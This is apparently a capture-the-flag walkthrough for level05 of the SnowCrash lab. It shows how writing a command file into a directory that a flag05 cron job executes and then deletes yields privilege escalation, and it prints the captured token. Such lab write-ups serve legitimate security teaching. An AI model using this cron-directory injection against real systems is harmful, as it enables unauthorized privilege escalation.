# Level05

```c
ls -la
total 12
dr-xr-x---+ 1 level05 level05  100 Mar  5  2016 .
d--x--x--x  1 root    users    340 Aug 30  2015 ..
-r-x------  1 level05 level05  220 Apr  3  2012 .bash_logout
-r-x------  1 level05 level05 3518 Aug 30  2015 .bashrc
-r-x------  1 level05 level05  675 Apr  3  2012 .profile
```
Nothing here so we try to find files owned by flag05
```
find / -user flag05 2>/dev/null
/usr/sbin/openarenaserver
/rofs/usr/sbin/openarenaserver
```
We take a look inside the file:
```
cat /usr/sbin/openarenaserver 
#!/bin/sh

for i in /opt/openarenaserver/* ; do
	(ulimit -t 5; bash -x "$i")
	rm -f "$i"
done
```
We see a script that go through all the files located in ```/opt/openarenaserver/```, execute them before deleted them.
We don't have the permissions to execute it so we have to search for something else.
We look for files named ```level05``` and take a look inside:
```
level05@SnowCrash:~$ find / -name "level05" 2>/dev/null
/var/mail/level05
/rofs/var/mail/level05
level05@SnowCrash:~$ cat /var/mail/level05 
*/2 * * * * su -c "sh /usr/sbin/openarenaserver" - flag05 
```
It's a cron job that executes every 2 minutes the script openarenaserver, with as the user flag05. We just have to write a command in a file in /opt/ioenarenaserver which will be execute by the script executed itself by the cron job.
```c
echo "getflag > /tmp/flag" > /opt/openarenaserver/flag
ls -la /opt/openarenaserver
total 4
drwxrwxr-x+ 2 root    root    60 Feb 18 16:18 .
drwxr-xr-x  1 root    root    60 Feb 18 14:40 ..
-rw-rw-r--+ 1 level05 level05 20 Feb 18 16:18 flag
```
We wait a moment.
```c
ls -la /opt/openarenaserver
total 0
drwxrwxr-x+ 2 root root 40 Feb 18 16:20 .
drwxr-xr-x  1 root root 60 Feb 18 14:40 ..
level05@SnowCrash:~$ cat /tmp/flag
Check flag.Here is your token : viuaaale9huek52boumoomioc
```
